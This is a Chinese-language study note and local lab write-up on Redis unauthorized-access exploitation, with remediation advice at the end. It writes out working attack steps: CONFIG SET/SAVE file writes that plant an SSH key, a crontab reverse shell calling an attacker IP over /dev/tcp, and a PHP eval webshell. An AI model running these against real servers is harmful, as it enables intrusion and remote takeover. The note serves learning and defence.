# Redis 未授权访问 — 漏洞原理与本地靶场实战

> 2026-12-03 学习笔记。本地自建 Redis 5.0 无密码靶场，完整走一遍「探测确认 → 任意文件写 → 修复验证」攻击链。

---

## 一、Redis 是什么

Redis 是**内存键值数据库**（NoSQL），默认端口 **6379**，常做缓存、会话存储。和 MySQL 的对比：

| | MySQL | Redis |
|---|---|---|
| 类型 | 关系型 | NoSQL 键值对 |
| 数据在哪 | 磁盘为主 | 内存为主 |
| 怎么操作 | SQL 语句 | `GET` / `SET` 键操作 |
| 默认端口 | 3306 | 6379 |

两个"特性"埋下祸根：**默认无密码** + **功能太强**（`CONFIG SET dir` + `SAVE` 能往磁盘任意位置写文件）。

## 二、漏洞清单（4 类，面试按这个框架答）

| # | 漏洞 | 类型 | 要点 |
|---|---|---|---|
| 1 | **未授权访问**（核心，90% 实战） | 配置缺陷 | 无密码 + 端口暴露 → 任意命令执行 → SAVE 任意文件写 → RCE |
| 2 | 弱口令爆破 | 认证问题 | 密码太弱（hydra 爆破后 = 类别 1 的全部危害） |
| 3 | 主从复制加载恶意模块 RCE | 设计缺陷 | `SLAVEOF` 恶意主节点 → 同步时 `MODULE LOAD` 恶意 `.so` → 命令执行；文件写受限时的替代武器 |
| 4 | Lua 沙箱逃逸 CVE | 代码漏洞 | CVE-2022-0543（**Debian 系特有**的打包缺陷）；CVE-2025-49844 RediShell（Lua UAF，**无需认证 RCE**，CVSS 10） |

## 三、未授权访问的利用：三落点

**漏洞 = 门没锁（未授权访问），武器 = 屋里有刀（SAVE 任意文件写）。** 两者凑齐才是完整攻击链。

`SAVE` 本来是"把内存数据备份到磁盘"的正常功能——`CONFIG SET dir` + `CONFIG SET dbfilename` 改掉备份的目录和文件名，**正常功能就成了任意路径文件写**。

### 落点 A：写 SSH 公钥 → 直接登录

```bash
ssh-keygen -t rsa
(echo -e "\n\n"; cat id_rsa.pub; echo -e "\n\n") | redis-cli -h 目标IP -x set sshkey
redis-cli -h 目标IP
> CONFIG SET dir /root/.ssh
> CONFIG SET dbfilename authorized_keys
> SAVE
ssh -i id_rsa root@目标IP
```

### 落点 B：写 crontab → 反弹 shell

```bash
> CONFIG SET dir /var/spool/cron
> CONFIG SET dbfilename root
> SET x "\n\n*/1 * * * * bash -i >& /dev/tcp/攻击者IP/9999 0>&1\n\n"
> SAVE
```

### 落点 C：写 webshell → 蚁剑连接

```bash
> CONFIG SET dir /var/www/html
> CONFIG SET dbfilename shell.php
> SET x "<?php eval($_POST[1]); ?>"
> SAVE
```

条件同 SQL 注入写文件：知道 web 路径、目录可写、会被解析。

## 四、本地靶场实战记录

### 环境搭建

真实 Redis 5.0.14.1 for Windows（`tporadowski/redis`），配置刻意无防护：

```text
# redis.conf
bind 127.0.0.1
port 6379
protected-mode no
```

启动与验证：

```powershell
Start-Process redis-lab\redis\redis-server.exe -ArgumentList "redis-lab\redis\redis.conf" -WindowStyle Hidden
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 ping
# PONG = 靶场正常
```

### Step 1 — 探测确认（踩点：证明门没锁 + 收集情报）

```powershell
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 info server
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 config get dir
```

实测输出（节选）：

```text
redis_version:5.0.14.1
os:Windows
process_id:22132
config_file:E:\...\redis-lab\redis\redis.conf      ← 绝对路径泄露！
1) "dir"
2) "E:\\...\\temp_20261123_01"                      ← 存盘目录可读
```

**没有任何密码拦截 = 未授权访问坐实**；`info` 泄露的绝对路径正是真实攻击里猜 web 根目录的情报来源。

### Step 2 — 任意文件写：种 webshell

```powershell
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 set x '<?php eval($_POST[1]); ?>'
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 config set dir 'E:\文件\Trae-CN\temp_20261123_01\redis-lab\www'
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 config set dbfilename shell.php
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 save
Get-Content redis-lab\www\shell.php
```

实测输出：

```text
REDIS0009?redis-ve5.0.14.1?...???x<?php eval($_POST[1]); ?>...
```

前缀 `REDIS0009` 是 RDB 存盘格式的二进制头（正常产物），**PHP 只解析 `<?php ... ?>` 之间的代码，照样执行**——真实攻击里也是如此。

### Step 3 — 修复验证：加密码

```powershell
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 config set requirepass 'MyStr0ng!Pass'
.\redis-lab\redis\redis-cli.exe -h 127.0.0.1 ping
# NOAUTH Authentication required.  ← 攻击者在 Step 1 就被挡住
```

## 五、为什么能成功

1. **未授权访问**是入口：默认无密码 + 端口可达，任何连接者都是超级管理员
2. **SAVE 滥用**是武器：`dir` + `dbfilename` 两个配置决定了写什么、写去哪——换路径就是换落点（webshell / SSH 公钥 / cron）
3. 三落点共同前提：**目标路径可写**；写 SSH 公钥还要求目标跑着 sshd

## 六、修复建议

1. **设置强密码**（`requirepass`）+ 开启 `protected-mode`
2. `bind 127.0.0.1` —— 只监听本地
3. `rename-command CONFIG ""` —— 禁用/改名危险命令
4. 云上注意安全组，6379 不暴露公网

## 面试速答

> Redis 漏洞四类：未授权访问（核心，SAVE 任意文件写三落点）、弱口令爆破、主从复制加载恶意模块 RCE、Lua 沙箱逃逸（CVE-2022-0543 Debian 特有 / CVE-2025-49844 全版本）。90% 实战是第一类，防御是强密码 + protected-mode + bind 本地 + 禁 CONFIG。
